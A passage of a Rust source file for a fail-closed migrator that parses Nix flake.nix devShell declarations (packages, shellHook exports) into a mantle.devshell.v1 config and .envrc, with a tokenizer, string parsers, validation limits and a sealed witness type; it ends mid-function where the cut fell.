//! Pure-Rust, fail-closed `flake.nix` -> `mantle.devshell.ncl` (`mantle.devshell.v1`) + `.envrc`
//! migrator.
//!
//! Parses Nix `devShells` / `mkShell` declarations (`packages`, `buildInputs`,
//! `nativeBuildInputs`, `pkgs.foo`, `with pkgs; [...]`) and `shellHook` `export KEY=VAL` lines,
//! rejects shell injection, Nix antiquotation, NUL bytes, and ASCII control characters fail-closed,
//! and mints a linear, non-forgeable sealed [`VerifiedFlakeMigration`] witness.

#![forbid(unsafe_code)]

use alloc::collections::BTreeMap;
use alloc::collections::BTreeSet;
use alloc::format;
use alloc::string::String;
use alloc::string::ToString;
use alloc::vec;
use alloc::vec::Vec;
use core::fmt;

use serde::Serialize;

/// Canonical schema version stamped into generated `mantle.devshell.ncl` documents.
pub const MANTLE_DEVSHELL_SCHEMA_V1: &str = "mantle.devshell.v1";

/// Maximum accepted `flake.nix` byte length before fail-closed rejection (512 KiB).
pub const MAX_FLAKE_INPUT_BYTES: usize = 512 * 1024;

/// Maximum repository identifier byte length.
pub const MAX_REPO_NAME_LEN: usize = 128;

/// Maximum number of migrated packages permitted in a single devshell.
pub const MAX_PACKAGES: usize = 256;

/// Maximum number of migrated environment variables permitted in a single devshell.
pub const MAX_ENV_VARS: usize = 256;

/// Maximum byte length of a single Nix package attribute path.
pub const MAX_PACKAGE_NAME_LEN: usize = 128;

/// Maximum byte length of an environment variable name.
pub const MAX_ENV_KEY_LEN: usize = 128;

/// Maximum byte length of an environment variable value.
pub const MAX_ENV_VALUE_LEN: usize = 1024;

/// Fail-closed error returned when a `flake.nix` cannot be safely migrated.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum FlakeMigrateError {
    /// Input source was empty or whitespace-only.
    EmptyInput,
    /// Input source exceeded [`MAX_FLAKE_INPUT_BYTES`].
    InputTooLarge { bytes: usize, max_bytes: usize },
    /// Repository identifier failed strict validation.
    InvalidRepoName(String),
    /// Source or metadata contained a NUL byte or forbidden ASCII control character.
    ForbiddenControlChar { offset: usize, byte: u8 },
    /// Input did not contain valid, balanced Nix syntax.
    MalformedSyntax(String),
    /// Input did not declare a recognizable `devShells`, `devShell`, or `mkShell` block.
    MissingDevShell,
    /// Devshell declaration contained zero extractable packages and zero environment exports.
    EmptyDevShell,
    /// A package list contained dynamic expressions, injection tokens, or invalid identifiers.
    UnsafePackageExpression(String),
    /// Package count exceeded [`MAX_PACKAGES`].
    TooManyPackages { count: usize, max: usize },
    /// `shellHook` contained non-export commands, Nix antiquotation, or shell-injection tokens.
    UnsafeShellHook(String),
    /// Environment variable name or value violated strict POSIX/safety rules.
    InvalidEnvExport(String),
    /// Environment variable count exceeded [`MAX_ENV_VARS`].
    TooManyEnvVars { count: usize, max: usize },
}

impl fmt::Display for FlakeMigrateError {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        match self {
            Self::EmptyInput => f.write_str("flake.nix input must not be empty"),
            Self::InputTooLarge { bytes, max_bytes } => {
                write!(f, "flake.nix input size {bytes} exceeds maximum bound {max_bytes}")
            }
            Self::InvalidRepoName(msg) => write!(f, "invalid repository name: {msg}"),
            Self::ForbiddenControlChar { offset, byte } => {
                write!(f, "forbidden control byte 0x{byte:02x} at byte offset {offset}")
            }
            Self::MalformedSyntax(msg) => write!(f, "malformed Nix syntax: {msg}"),
            Self::MissingDevShell => {
                f.write_str("flake.nix does not contain a recognizable devShells or mkShell declaration")
            }
            Self::EmptyDevShell => {
                f.write_str("devshell declaration produced zero migrated packages and zero environment exports")
            }
            Self::UnsafePackageExpression(msg) => write!(f, "rejected package expression: {msg}"),
            Self::TooManyPackages { count, max } => {
                write!(f, "devshell declares {count} packages (maximum allowed is {max})")
            }
            Self::UnsafeShellHook(msg) => write!(f, "rejected shellHook content: {msg}"),
            Self::InvalidEnvExport(msg) => write!(f, "invalid environment export: {msg}"),
            Self::TooManyEnvVars { count, max } => {
                write!(f, "devshell exports {count} environment variables (maximum allowed is {max})")
            }
        }
    }
}

impl core::error::Error for FlakeMigrateError {}

/// Normalized tool specification derived from a migrated `flake.nix` package entry.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct MigratedToolSpec {
    /// Original normalized attribute path from `flake.nix` (with leading `pkgs.` stripped).
    pub source_attr: String,
    /// Canonical tool key in `mantle.devshell.ncl` (`required_tools`).
    pub tool_key: String,
    /// Executable binary name resolved by Mantle.
    pub bin: String,
    /// Human-readable description stamped into `ToolSpec`.
    pub description: String,
    /// Ordered store directory name prefixes for zero-Nix resolution.
    pub store_name_prefixes: Vec<String>,
}

/// Normalized pkg-config development library derived from a migrated `flake.nix` entry.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct MigratedPkgConfigSpec {
    /// Original normalized attribute path from `flake.nix`.
    pub source_attr: String,
    /// Canonical key in `mantle.devshell.ncl` (`pkgconfig_deps`).
    pub dep_key: String,
    /// pkg-config package identifier (for example `"openssl"`).
    pub package: String,
    /// Expected `.pc` metadata filename (for example `"openssl.pc"`).
    pub pc_file: String,
    /// Human-readable description stamped into `PkgConfigSpec`.
    pub description: String,
    /// Ordered store directory name prefixes for zero-Nix resolution.
    pub store_name_prefixes: Vec<String>,
    /// Required store suffix (for example `"-dev"`).
    pub required_suffix: String,
    /// Subdirectory containing `.pc` metadata (default `"lib/pkgconfig"`).
    pub subdir: String,
}

/// Linear, non-forgeable sealed witness proving a `flake.nix` input passed fail-closed parsing,
/// shell-injection rejection, and deterministic `mantle.devshell.v1` + `.envrc` generation.
///
/// External callers cannot struct-construct, clone, copy, default-construct, or deserialize this
/// witness; it is minted exclusively by [`migrate_flake_nix`].
///
/// ```
/// use crunch_shell_core::flake_migrate::MANTLE_DEVSHELL_SCHEMA_V1;
/// use crunch_shell_core::flake_migrate::migrate_flake_nix;
///
/// let flake = r#"
/// {
///   outputs = { self, nixpkgs }: {
///     devShells.x86_64-linux.default = nixpkgs.legacyPackages.x86_64-linux.mkShell {
///       packages = with pkgs; [ rustc cargo clang mold ];
///       shellHook = ''
///         export RUST_LOG="info"
///       '';
///     };
///   };
/// }
/// "#;
/// let witness = migrate_flake_nix(flake, "OnixResearch/example").unwrap();
/// assert_eq!(witness.schema(), MANTLE_DEVSHELL_SCHEMA_V1);
/// assert!(witness.devshell_ncl().contains("mantle.devshell.v1"));
/// assert!(witness.envrc().contains("use mantle"));
/// ```
///
/// ```compile_fail
/// use std::collections::BTreeMap;
/// use crunch_shell_core::flake_migrate::VerifiedFlakeMigration;
///
/// let _forged = VerifiedFlakeMigration {
///     schema: "mantle.devshell.v1".to_string(),
///     repo: "forged/repo".to_string(),
///     tools: Vec::new(),
///     pkgconfig_deps: Vec::new(),
///     env_vars: BTreeMap::new(),
///     devshell_ncl: String::new(),
///     envrc: String::new(),
///     _seal: (),
/// };
/// ```
///
/// ```compile_fail
/// use crunch_shell_core::flake_migrate::VerifiedFlakeMigration;
///
/// fn assert_clone<T: Clone>() {}
/// assert_clone::<VerifiedFlakeMigration>();
/// ```
///
/// ```compile_fail
/// use crunch_shell_core::flake_migrate::VerifiedFlakeMigration;
///
/// fn assert_copy<T: Copy>() {}
/// assert_copy::<VerifiedFlakeMigration>();
/// ```
///
/// ```compile_fail
/// use crunch_shell_core::flake_migrate::VerifiedFlakeMigration;
///
/// fn assert_default<T: Default>() {}
/// assert_default::<VerifiedFlakeMigration>();
/// ```
///
/// ```compile_fail
/// use crunch_shell_core::flake_migrate::VerifiedFlakeMigration;
/// use serde::Deserialize;
///
/// fn assert_deserialize<'de, T: Deserialize<'de>>() {}
/// assert_deserialize::<VerifiedFlakeMigration>();
/// ```
#[derive(Debug, PartialEq, Eq, Serialize)]
pub struct VerifiedFlakeMigration {
    schema: String,
    repo: String,
    tools: Vec<MigratedToolSpec>,
    pkgconfig_deps: Vec<MigratedPkgConfigSpec>,
    env_vars: BTreeMap<String, String>,
    devshell_ncl: String,
    envrc: String,
    #[serde(skip)]
    _seal: (),
}

impl VerifiedFlakeMigration {
    /// Canonical devshell schema identifier (`"mantle.devshell.v1"`).
    pub fn schema(&self) -> &str {
        &self.schema
    }

    /// Validated repository identifier stamped into `mantle.devshell.ncl`.
    pub fn repo(&self) -> &str {
        &self.repo
    }

    /// Deterministically ordered migrated tool specifications.
    pub fn tools(&self) -> &[MigratedToolSpec] {
        &self.tools
    }

    /// Deterministically ordered migrated pkg-config library specifications.
    pub fn pkgconfig_deps(&self) -> &[MigratedPkgConfigSpec] {
        &self.pkgconfig_deps
    }

    /// Deterministically sorted environment exports extracted from `shellHook`.
    pub fn env_vars(&self) -> &BTreeMap<String, String> {
        &self.env_vars
    }

    /// Rendered `mantle.devshell.ncl` (`mantle.devshell.v1`) source text.
    pub fn devshell_ncl(&self) -> &str {
        &self.devshell_ncl
    }

    /// Rendered `.envrc` contents (`use mantle`).
    pub fn envrc(&self) -> &str {
        &self.envrc
    }
}

/// Fail-closed migration entry point converting `flake.nix` into a verified `mantle.devshell.ncl`
/// (`mantle.devshell.v1`) and `.envrc` (`use mantle`), returning a sealed
/// [`VerifiedFlakeMigration`] witness.
pub fn migrate_flake_nix(source: &str, repo_name: &str) -> Result<VerifiedFlakeMigration, FlakeMigrateError> {
    validate_input_bytes(source)?;
    validate_repo_name(repo_name)?;

    let tokens = tokenize_nix(source)?;
    verify_balanced_delimiters(&tokens)?;

    let extracted = extract_devshell_data(&tokens)?;
    if !extracted.found_devshell {
        return Err(FlakeMigrateError::MissingDevShell);
    }

    let mut tools_by_key: BTreeMap<String, MigratedToolSpec> = BTreeMap::new();
    let mut pkgconfig_by_key: BTreeMap<String, MigratedPkgConfigSpec> = BTreeMap::new();

    for raw_attr in &extracted.raw_packages {
        classify_package(raw_attr, &mut tools_by_key, &mut pkgconfig_by_key)?;
    }

    if tools_by_key.is_empty() && pkgconfig_by_key.is_empty() && extracted.env_vars.is_empty() {
        return Err(FlakeMigrateError::EmptyDevShell);
    }

    let tools: Vec<MigratedToolSpec> = tools_by_key.into_values().collect();
    let pkgconfig_deps: Vec<MigratedPkgConfigSpec> = pkgconfig_by_key.into_values().collect();
    let devshell_ncl = render_devshell_ncl(repo_name, &tools, &pkgconfig_deps, &extracted.env_vars);
    let envrc = render_envrc(repo_name);

    Ok(VerifiedFlakeMigration {
        schema: MANTLE_DEVSHELL_SCHEMA_V1.to_string(),
        repo: repo_name.to_string(),
        tools,
        pkgconfig_deps,
        env_vars: extracted.env_vars,
        devshell_ncl,
        envrc,
        _seal: (),
    })
}

fn validate_input_bytes(source: &str) -> Result<(), FlakeMigrateError> {
    if source.len() > MAX_FLAKE_INPUT_BYTES {
        return Err(FlakeMigrateError::InputTooLarge {
            bytes: source.len(),
            max_bytes: MAX_FLAKE_INPUT_BYTES,
        });
    }
    for (offset, &byte) in source.as_bytes().iter().enumerate() {
        if byte == 0 || (byte < 0x20 && !matches!(byte, b'\n' | b'\r' | b'\t')) || byte == 0x7F {
            return Err(FlakeMigrateError::ForbiddenControlChar { offset, byte });
        }
    }
    if source.trim().is_empty() {
        return Err(FlakeMigrateError::EmptyInput);
    }
    Ok(())
}

fn validate_repo_name(repo_name: &str) -> Result<(), FlakeMigrateError> {
    if repo_name.is_empty() {
        return Err(FlakeMigrateError::InvalidRepoName("repository name must not be empty".to_string()));
    }
    if repo_name.len() > MAX_REPO_NAME_LEN {
        return Err(FlakeMigrateError::InvalidRepoName(format!("repository name exceeds {MAX_REPO_NAME_LEN} bytes")));
    }
    if repo_name.starts_with('/') || repo_name.ends_with('/') || repo_name.contains("..") {
        return Err(FlakeMigrateError::InvalidRepoName(
            "repository name must not start/end with '/' or contain '..'".to_string(),
        ));
    }
    for (offset, &byte) in repo_name.as_bytes().iter().enumerate() {
        if byte == 0 || byte < 0x20 || byte == 0x7F {
            return Err(FlakeMigrateError::ForbiddenControlChar { offset, byte });
        }
        let ok = byte.is_ascii_alphanumeric() || matches!(byte, b'.' | b'_' | b'-' | b'/');
        if !ok {
            return Err(FlakeMigrateError::InvalidRepoName(format!(
                "character {:?} is not allowed in repository name",
                char::from(byte)
            )));
        }
    }
    Ok(())
}

#[derive(Debug, Clone, PartialEq, Eq)]
enum NixToken {
    Ident(String),
    StringLit { value: String, has_antiquotation: bool },
    LBrace,
    RBrace,
    LBracket,
    RBracket,
    LParen,
    RParen,
    Equals,
    Semicolon,
    Dot,
    PlusPlus,
    Colon,
    Comma,
    Other(char),
}

fn tokenize_nix(source: &str) -> Result<Vec<NixToken>, FlakeMigrateError> {
    let bytes = source.as_bytes();
    let len = bytes.len();
    let mut i = 0_usize;
    let mut tokens = Vec::new();

    while i < len {
        let b = bytes[i];

        // Skip ASCII whitespace.
        if b.is_ascii_whitespace() {
            i += 1;
            continue;
        }

        // Line comment: `# ...`
        if b == b'#' {
            i += 1;
            while i < len && bytes[i] != b'\n' {
                i += 1;
            }
            continue;
        }

        // Block comment: `/* ... */`
        if b == b'/' && i + 1 < len && bytes[i + 1] == b'*' {
            i += 2;
            let mut closed = false;
            while i + 1 < len {
                if bytes[i] == b'*' && bytes[i + 1] == b'/' {
                    i += 2;
                    closed = true;
                    break;
                }
                i += 1;
            }
            if !closed {
                return Err(FlakeMigrateError::MalformedSyntax("unterminated /* ... */ block comment".to_string()));
            }
            continue;
        }

        // Indented multiline string: `'' ... ''`
        if b == b'\'' && i + 1 < len && bytes[i + 1] == b'\'' {
            let (value, has_antiquotation, next_i) = parse_indented_string(source, i)?;
            tokens.push(NixToken::StringLit {
                value,
                has_antiquotation,
            });
            i = next_i;
            continue;
        }

        // Double-quoted string: `"..."`
        if b == b'"' {
            let (value, has_antiquotation, next_i) = parse_double_quoted_string(source, i)?;
            tokens.push(NixToken::StringLit {
                value,
                has_antiquotation,
            });
            i = next_i;
            continue;
        }

        // List concatenation operator `++`.
        if b == b'+' && i + 1 < len && bytes[i + 1] == b'+' {
            tokens.push(NixToken::PlusPlus);
            i += 2;
            continue;
        }

        // Single-character punctuation.
        match b {
            b'{' => {
                tokens.push(NixToken::LBrace);
                i += 1;
                continue;
            }
            b'}' => {
                tokens.push(NixToken::RBrace);
                i += 1;
                continue;
            }
            b'[' => {
                tokens.push(NixToken::LBracket);
                i += 1;
                continue;
            }
            b']' => {
                tokens.push(NixToken::RBracket);
                i += 1;
                continue;
            }
            b'(' => {
                tokens.push(NixToken::LParen);
                i += 1;
                continue;
            }
            b')' => {
                tokens.push(NixToken::RParen);
                i += 1;
                continue;
            }
            b'=' => {
                tokens.push(NixToken::Equals);
                i += 1;
                continue;
            }
            b';' => {
                tokens.push(NixToken::Semicolon);
                i += 1;
                continue;
            }
            b'.' => {
                tokens.push(NixToken::Dot);
                i += 1;
                continue;
            }
            b':' => {
                tokens.push(NixToken::Colon);
                i += 1;
                continue;
            }
            b',' => {
                tokens.push(NixToken::Comma);
                i += 1;
                continue;
            }
            _ => {}
        }

        // Nix identifier: `[A-Za-z_][A-Za-z0-9_'-]*`
        if b.is_ascii_alphabetic() || b == b'_' {
            let start = i;
            i += 1;
            while i < len {
                let c = bytes[i];
                if c.is_ascii_alphanumeric() || matches!(c, b'_' | b'-' | b'\'') {
                    i += 1;
                } else {
                    break;
                }
            }
            tokens.push(NixToken::Ident(source[start..i].to_string()));
            continue;
        }

        // Any other UTF-8 character (numbers, operators, etc.).
        let ch = source[i..]
            .chars()
            .next()
            .ok_or_else(|| FlakeMigrateError::MalformedSyntax("unexpected end of UTF-8 stream".to_string()))?;
        tokens.push(NixToken::Other(ch));
        i += ch.len_utf8();
    }

    Ok(tokens)
}

fn parse_double_quoted_string(source: &str, start: usize) -> Result<(String, bool, usize), FlakeMigrateError> {
    let bytes = source.as_bytes();
    let len = bytes.len();
    let mut i = start + 1;
    let mut out = String::new();
    let mut has_antiquotation = false;

    while i < len {
        let b = bytes[i];
        if b == b'"' {
            return Ok((out, has_antiquotation, i + 1));
        }
        if b == b'\\' {
            if i + 1 >= len {
                return Err(FlakeMigrateError::MalformedSyntax(
                    "unterminated escape in double-quoted string".to_string(),
                ));
            }
            let esc_ch = source[i + 1..].chars().next().ok_or_else(|| {
                FlakeMigrateError::MalformedSyntax("unterminated escape in double-quoted string".to_string())
            })?;
            match esc_ch {
                'n' => out.push('\n'),
                'r' => out.push('\r'),
                't' => out.push('\t'),
                '"' => out.push('"'),
                '\\' => out.push('\\'),
                '$' => out.push('$'),
                other => out.push(other),
            }
            i += 1 + esc_ch.len_utf8();
            continue;
        }
        if b == b'$' && i + 1 < len && bytes[i + 1] == b'{' {
            has_antiquotation = true;
            // Track nested `${ ... }` so embedded quotes do not prematurely close the outer string.
            out.push_str("${");
            i += 2;
            let mut brace_depth = 1_usize;
            while i < len && brace_depth > 0 {
                let c = source[i..]
                    .chars()
                    .next()
                    .ok_or_else(|| FlakeMigrateError::MalformedSyntax("unterminated antiquotation".to_string()))?;
                if c == '{' {
                    brace_depth += 1;
                } else if c == '}' {
                    brace_depth -= 1;
                }
                out.push(c);
                i += c.len_utf8();
            }
            if brace_depth != 0 {
                return Err(FlakeMigrateError::MalformedSyntax("unterminated ${...} antiquotation".to_string()));
            }
            continue;
        }
        let ch = source[i..]
            .chars()
            .next()
            .ok_or_else(|| FlakeMigrateError::MalformedSyntax("unterminated double-quoted string".to_string()))?;
        out.push(ch);
        i += ch.len_utf8();
    }

    Err(FlakeMigrateError::MalformedSyntax("unterminated double-quoted string literal".to_string()))
}

fn parse_indented_string(source: &str, start: usize) -> Result<(String, bool, usize), FlakeMigrateError> {
    let bytes = source.as_bytes();
    let len = bytes.len();
    let mut i = start + 2;
    let mut out = String::new();
    let mut has_antiquotation = false;

    while i < len {
        if bytes[i] == b'\'' && i + 1 < len && bytes[i + 1] == b'\'' {
            // Handle Nix indented-string escapes: `'''`, `''$`, `''\<c>`.
            if i + 2 < len {
                match bytes[i + 2] {
                    b'\'' => {
                        out.push_str("''");
                        i += 3;
                        continue;
                    }
                    b'$' => {
                        out.push('$');
                        i += 3;
                        continue;
                    }
                    b'\\' => {
                        if i + 3 >= len {
                            return Err(FlakeMigrateError::MalformedSyntax(
                                "unterminated escape in ''...'' string".to_string(),
                            ));
                        }
                        let esc_ch = source[i + 3..].chars().next().ok_or_else(|| {
                            FlakeMigrateError::MalformedSyntax("unterminated escape in ''...'' string".to_string())
                        })?;
                        match esc_ch {
                            'n' => out.push('\n'),
                            'r' => out.push('\r'),
                            't' => out.push('\t'),
                            other => out.push(other),
                        }
                        i += 3 + esc_ch.len_utf8();
                        continue;
                    }
                    _ => {}
                }
            }
            return Ok((out, has_antiquotation, i + 2));
        }

        if bytes[i] == b'$' && i + 1 < len && bytes[i + 1] == b'{' {
            has_antiquotation = true;
            out.push_str("${");
            i += 2;
            let mut brace_depth = 1_usize;
            while i < len && brace_depth > 0 {
                let c = source[i..].chars().next().ok_or_else(|| {
                    FlakeMigrateError::MalformedSyntax("unterminated ${...} in ''...'' string".to_string())
                })?;
                if c == '{' {
                    brace_depth += 1;
                } else if c == '}' {
                    brace_depth -= 1;
                }
                out.push(c);
                i += c.len_utf8();
            }
            if brace_depth != 0 {
                return Err(FlakeMigrateError::MalformedSyntax(
                    "unterminated ${...} antiquotation in ''...'' string".to_string(),
                ));
            }
            continue;
        }

        let ch = source[i..]
            .chars()
            .next()
            .ok_or_else(|| FlakeMigrateError::MalformedSyntax("unterminated ''...'' string".to_string()))?;
        out.push(ch);
        i += ch.len_utf8();
    }

    Err(FlakeMigrateError::MalformedSyntax("unterminated ''...'' indented string literal".to_string()))
}

fn verify_balanced_delimiters(tokens: &[NixToken]) -> Result<(), FlakeMigrateError> {
    let mut stack: Vec<char> = Vec::new();
    for tok in tokens {
        match tok {
            NixToken::LBrace => stack.push('{'),
            NixToken::LBracket => stack.push('['),
            NixToken::LParen => stack.push('('),
            NixToken::RBrace if stack.pop() != Some('{') => {
                return Err(FlakeMigrateError::MalformedSyntax("unmatched '}'".to_string()));
            }
            NixToken::RBracket if stack.pop() != Some('[') => {
                return Err(FlakeMigrateError::MalformedSyntax("unmatched ']'".to_string()));
            }
            NixToken::RParen if stack.pop() != Some('(') => {
                return Err(FlakeMigrateError::MalformedSyntax("unmatched ')'".to_string()));
            }
            _ => {}
        }
    }
    if let Some(open) = stack.pop() {
        return Err(FlakeMigrateError::MalformedSyntax(format!("unclosed '{open}' delimiter")));
    }
    Ok(())
}

struct ExtractedDevShell {
    found_devshell: bool,
    raw_packages: Vec<String>,
    env_vars: BTreeMap<String, String>,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
struct ScopeFrame {
    target_depth: usize,
    ends_on_semicolon: bool,
}

fn extract_devshell_data(tokens: &[NixToken]) -> Result<ExtractedDevShell, FlakeMigrateError> {
    let mut found_devshell = false;
    let mut raw_packages: Vec<String> = Vec::new();
    let mut seen_packages: BTreeSet<String> = BTreeSet::new();
    let mut env_vars: BTreeMap<String, String> = BTreeMap::new();

    let mut depth = 0_usize;
    let mut active_scopes: Vec<ScopeFrame> = Vec::new();
    let mut i = 0_usize;

    while i < tokens.len() {
        // Close any scopes that have unwound past their target depth.
        while let Some(top) = active_scopes.last().copied() {
            if !top.ends_on_semicolon && depth < top.target_depth {
                active_scopes.pop();
            } else {
                break;
            }
        }

        match &tokens[i] {
            NixToken::LBrace | NixToken::LBracket | NixToken::LParen => {
                depth += 1;
                i += 1;
            }
            NixToken::RBrace | NixToken::RBracket | NixToken::RParen => {
                depth = depth.saturating_sub(1);
                while let Some(top) = active_scopes.last().copied() {
                    if depth < top.target_depth {
                        active_scopes.pop();
                    } else {
                        break;
                    }
                }
                i += 1;
            }
            NixToken::Semicolon => {
                while let Some(top) = active_scopes.last().copied() {
                    if top.ends_on_semicolon && depth == top.target_depth {
                        active_scopes.pop();
                    } else {
                        break;
                    }
                }
                i += 1;
            }
            NixToken::Ident(name) => {
                let in_devshell_scope = !active_scopes.is_empty();

                // Detect `devShells... = ...;` or `devShell... = ...;` attribute binding.
                if matches!(name.as_str(), "devShells" | "devShell") && is_attr_binding_start(tokens, i) {
                    found_devshell = true;
                    active_scopes.push(ScopeFrame {
                        target_depth: depth,
                        ends_on_semicolon: true,
                    });
                    i += 1;
                    continue;
                }

                // Detect `mkShell { ... }` or `mkShellNoCC { ... }` call (including `pkgs.mkShell`).
                if matches!(name.as_str(), "mkShell" | "mkShellNoCC") {
                    found_devshell = true;
                    if let Some(body_open) = find_mkshell_body_start(tokens, i + 1) {
                        depth += 1;
                        active_scopes.push(ScopeFrame {
                            target_depth: depth,
                            ends_on_semicolon: false,
                        });
                        i = body_open + 1;
                        continue;
                    }
                    i += 1;
                    continue;
                }

                // Inside devshell scope, extract package lists and `shellHook`.
                if in_devshell_scope
                    && matches!(name.as_str(), "packages" | "buildInputs" | "nativeBuildInputs")
                    && matches!(tokens.get(i + 1), Some(NixToken::Equals))
                {
                    let (parsed_pkgs, next_i) = parse_package_list_binding(tokens, i + 2)?;
                    for pkg in parsed_pkgs {
                        if seen_packages.insert(pkg.clone()) {
                            if raw_packages.len() >= MAX_PACKAGES {
                                return Err(FlakeMigrateError::TooManyPackages {
                                    count: raw_packages.len() + 1,
                                    max: MAX_PACKAGES,
                                });
                            }
                            raw_packages.push(pkg);
                        }
                    }
                    i = next_i;
                    continue;
                }

                if in_devshell_scope && name == "shellHook" && matches!(tokens.get(i + 1), Some(NixToken::Equals)) {
                    let next_i = parse_shell_hook_binding(tokens, i + 2, &mut env_vars)?;
                    i = next_i;
                    continue;
                }

                i += 1;
            }
            _ => {
                i += 1;
            }
        }
    }

    Ok(ExtractedDevShell {
        found_devshell,
        raw_packages,
        env_vars,
    })
}

fn is_attr_binding_start(tokens: &[NixToken], idx: usize) -> bool {
    let mut cursor = idx + 1;
    while cursor < tokens.len() {
        match &tokens[cursor] {
            NixToken::Equals => return true,
            NixToken::Dot => {
                cursor += 1;
                match tokens.get(cursor) {
                    Some(NixToken::Ident(_)) | Some(NixToken::StringLit { .. }) => {
                        cursor += 1;
                    }
                    _ => return false,
                }
            }
            _ => return false,
        }
    }
    false
}

fn find_mkshell_body_start(tokens: &[NixToken], mut idx: usize) -> Option<usize> {
    // Allow optional `with <expr>;` wrappers directly before `{ ... }` or `({ ... })`.
    while idx < tokens.len() {
        match &tokens[idx] {
            NixToken::LBrace => return Some(idx),
            NixToken::LParen => {
                // Step inside `( ... )` if it wraps `with pkgs; { ... }` or `{ ... }`.
                return Some(idx);
            }
            NixToken::Ident(kw) if kw == "with" => {
                idx += 1;
                while idx < tokens.len() && !matches!(tokens[idx], NixToken::Semicolon) {
                    idx += 1;
                }
                if idx < tokens.len() {
                    idx += 1;
                }
            }
            _ => return None,
        }
    }
    None
}

fn parse_package_list_binding(tokens: &[NixToken], mut idx: usize) -> Result<(Vec<String>, usize), FlakeMigrateError> {
    let mut collected = Vec::new();
    let mut parsed_any_list = false;
    let mut expect_list = true;

    while expect_list && idx < tokens.len() {
        expect_list = false;

        // Unwrap optional parenthesized list expression `(with pkgs; [ ... ])`.
        let mut open_parens = 0_usize;
        while matches!(tokens.get(idx), Some(NixToken::LParen)) {
            open_parens += 1;
            idx += 1;
        }

        // Skip zero or more `with <attr-path>;` prefixes.
        while matches!(tokens.get(idx), Some(NixToken::Ident(kw)) if kw == "with") {
            idx = skip_with_clause(tokens, idx)?;
        }

        if !matches!(tokens.get(idx), Some(NixToken::LBracket)) {
            return Err(FlakeMigrateError::UnsafePackageExpression(
                "expected '[ ... ]' package list (dynamic Nix expressions are rejected fail-closed)".to_string(),
            ));
        }
        parsed_any_list = true;
        idx += 1; // consume '['

        while idx < tokens.len() {
            if matches!(tokens[idx], NixToken::RBracket) {
                idx += 1; // consume ']'
                break;
            }
            let (pkg_attr, next_i) = parse_single_package_attr(tokens, idx)?;
            collected.push(pkg_attr);
            idx = next_i;
        }

        for _ in 0..open_parens {
            if !matches!(tokens.get(idx), Some(NixToken::RParen)) {
                return Err(FlakeMigrateError::UnsafePackageExpression(
                    "expected ')' closing parenthesized package list".to_string(),
                ));
            }
            idx += 1;
        }

        if matches!(tokens.get(idx), Some(NixToken::PlusPlus)) {
            idx += 1;
            expect_list = true;
        }
    }

    if expect_list {
        return Err(FlakeMigrateError::UnsafePackageExpression(
            "dangling '++' without right-hand package list".to_string(),
        ));
    }

    if !parsed_any_list {
        return Err(FlakeMigrateError::UnsafePackageExpression("package binding did not contain a list".to_string()));
    }

    if !matches!(tokens.get(idx), Some(NixToken::Semicolon)) {
        return Err(FlakeMigrateError::UnsafePackageExpression(
            "expected ';' terminating package list binding (unsupported expression tail)".to_string(),
        ));
    }

    Ok((collected, idx + 1))
}

fn skip_with_clause(tokens: &[NixToken], mut idx: usize) -> Result<usize, FlakeMigrateError> {
    idx += 1; // consume `with`
    let mut saw_ident = false;
    while idx < tokens.len() {
        match &tokens[idx] {
            NixToken::Ident(seg) => {
                validate_attr_segment(seg)?;
                saw_ident = true;
                idx += 1;
            }
            NixToken::Dot => {
                idx += 1;
            }
            NixToken::Semicolon => {
                if !saw_ident {
                    return Err(FlakeMigrateError::UnsafePackageExpression(
                        "empty `with ;` clause in package list".to_string(),
                    ));
                }
                return Ok(idx + 1);
            }
            _ => {
                return Err(FlakeMigrateError::UnsafePackageExpression(
                    "unsupported token inside `with ...;` clause".to_string(),
                ));
            }
        }
    }
    Err(FlakeMigrateError::MalformedSyntax("unterminated `with` clause".to_string()))
}

fn parse_single_package_attr(tokens: &[NixToken], mut idx: usize) -> Result<(String, usize), FlakeMigrateError> {
    let mut segments: Vec<String> = Vec::new();

    match tokens.get(idx) {
        Some(NixToken::Ident(first)) => {
            if matches!(first.as_str(), "with" | "let" | "in" | "if" | "then" | "else" | "import") {
                return Err(FlakeMigrateError::UnsafePackageExpression(format!(
                    "dynamic Nix keyword `{first}` is not permitted inside a static package list"
                )));
            }
            validate_attr_segment(first)?;
            segments.push(first.clone());
            idx += 1;
        }
        Some(NixToken::StringLit {
            value,
            has_antiquotation,
        }) => {
            if *has_antiquotation {
                return Err(FlakeMigrateError::UnsafePackageExpression(
                    "Nix antiquotation ${...} is not permitted in package names".to_string(),
                ));
            }
            validate_attr_segment(value)?;
            segments.push(value.clone());
            idx += 1;
        }
        other => {
            return Err(FlakeMigrateError::UnsafePackageExpression(format!(
                "unsupported token {other:?} inside package list"
            )));
        }
    }

    while matches!(tokens.get(idx), Some(NixToken::Dot)) {
        idx += 1;
        match tokens.get(idx) {
            Some(NixToken::Ident(seg)) => {
                validate_attr_segment(seg)?;
                segments.push(seg.clone());
                idx += 1;
            }
            Some(NixToken::StringLit {
                value,
                has_antiquotation,
            }) => {
                if *has_antiquotation {
                    return Err(FlakeMigrateError::UnsafePackageExpression(
                        "Nix antiquotation ${...} is not permitted in package attribute path".to_string(),
                    ));
                }
                validate_attr_segment(value)?;
                segments.push(value.clone());
                idx += 1;
            }
            _ => {
                return Err(FlakeMigrateError::UnsafePackageExpression(
                    "expected attribute segment after '.' in package path".to_string(),
                ));
            }
        }
    }

    // Strip standard nixpkgs scope prefixes (`pkgs.`, `final.`, `prev.`).
    let normalized_segments = if segments.len() >= 2 && matches!(segments[0].as_str(), "pkgs" | "final" | "prev") {
        &segments[1..]
    } else {
        &segments[..]
    };

    let joined = normalized_segments.join(".");
    if joined.len() > MAX_PACKAGE_NAME_LEN {
        return Err(FlakeMigrateError::UnsafePackageExpression(format!(
            "package attribute `{joined}` exceeds {MAX_PACKAGE_NAME_LEN} bytes"
        )));
    }

    Ok((joined, idx))
}

fn validate_attr_segment(seg: &str) -> Result<(), FlakeMigrateError> {
    if seg.is_empty() {
        return Err(FlakeMigrateError::UnsafePackageExpression("empty package attribute segment".to_string()));
    }
    if seg.len() > MAX_PACKAGE_NAME_LEN {
        return Err(FlakeMigrateError::UnsafePackageExpression(format!(
